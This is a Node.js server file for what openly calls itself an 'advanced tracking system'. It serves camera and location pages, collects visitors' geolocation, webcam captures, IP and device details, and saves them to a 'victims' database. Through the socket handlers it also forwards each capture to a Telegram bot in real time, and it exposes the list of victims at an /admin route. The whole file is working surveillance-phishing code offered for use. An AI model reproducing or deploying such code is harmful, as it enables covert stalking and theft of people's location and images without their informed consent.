const express = require('express');
const http = require('http');
const socketIo = require('socket.io');
const path = require('path');
const fs = require('fs');
require('dotenv').config();

// Initialize app
const app = express();
const server = http.createServer(app);
const io = socketIo(server);
const PORT = process.env.PORT || 3000;

// Middleware
app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(express.static('public'));
app.use(require('cors')());
app.use(require('helmet')());

// User agent parsing
const useragent = require('express-useragent');
app.use(useragent.express());

// Create necessary directories
const directories = ['data', 'data/logs', 'data/images', 'public/assets'];
directories.forEach(dir => {
    if (!fs.existsSync(dir)) {
        fs.mkdirSync(dir, { recursive: true });
    }
});

// Initialize database
const DB_FILE = 'data/victims.json';
if (!fs.existsSync(DB_FILE)) {
    fs.writeFileSync(DB_FILE, JSON.stringify([], null, 2));
}

// Routes
app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'public/index.html'));
});

app.get('/camera', (req, res) => {
    res.sendFile(path.join(__dirname, 'public/camera.html'));
});

app.get('/location', (req, res) => {
    res.sendFile(path.join(__dirname, 'public/location.html'));
});

// API Routes
app.use('/api', require('./routes/api'));
app.use('/webhook', require('./routes/webhook'));

// Track visitor
app.use((req, res, next) => {
    const tracker = require('./middleware/tracker');
    tracker.track(req);
    next();
});

// Socket.io for real-time tracking
io.on('connection', (socket) => {
    console.log('New client connected:', socket.id);
    
    socket.on('location_data', (data) => {
        console.log('Location received:', data);
        require('./utils/telegram').sendLocation(data);
        
        // Store in database
        const victims = JSON.parse(fs.readFileSync(DB_FILE));
        victims.push({
            ...data,
            timestamp: new Date().toISOString(),
            socket_id: socket.id
        });
        fs.writeFileSync(DB_FILE, JSON.stringify(victims, null, 2));
    });
    
    socket.on('camera_capture', (imageData) => {
        console.log('Camera capture received');
        require('./utils/telegram').sendPhoto(imageData);
        
        // Save image
        const fileName = `data/images/capture_${Date.now()}.png`;
        const base64Data = imageData.replace(/^data:image\/png;base64,/, "");
        fs.writeFileSync(fileName, base64Data, 'base64');
    });
    
    socket.on('disconnect', () => {
        console.log('Client disconnected:', socket.id);
    });
});

// Admin endpoint to view data
app.get('/admin', (req, res) => {
    const victims = JSON.parse(fs.readFileSync(DB_FILE));
    res.json({
        total_victims: victims.length,
        victims: victims
    });
});

// Start server
server.listen(PORT, () => {
    console.log(`
    ╔══════════════════════════════════════════════╗
    ║      ADVANCED TRACKING SYSTEM ONLINE         ║
    ║                                              ║
    ║  📍 URL: http://localhost:${PORT}              ║
    ║  📊 Admin: http://localhost:${PORT}/admin      ║
    ║  🤖 Telegram Bot: @${process.env.BOT_USERNAME || 'YOUR_BOT'} ║
    ║                                              ║
    ║  🔒 Tracking: IP, Location, Camera, Device   ║
    ║  📱 Real-time notifications to Telegram      ║
    ║  💾 Local database storage                   ║
    ╚══════════════════════════════════════════════╝
    `);
    
    // Initialize Telegram bot
    if (process.env.TELEGRAM_BOT_TOKEN) {
        require('./utils/telegram').initialize();
    }
});
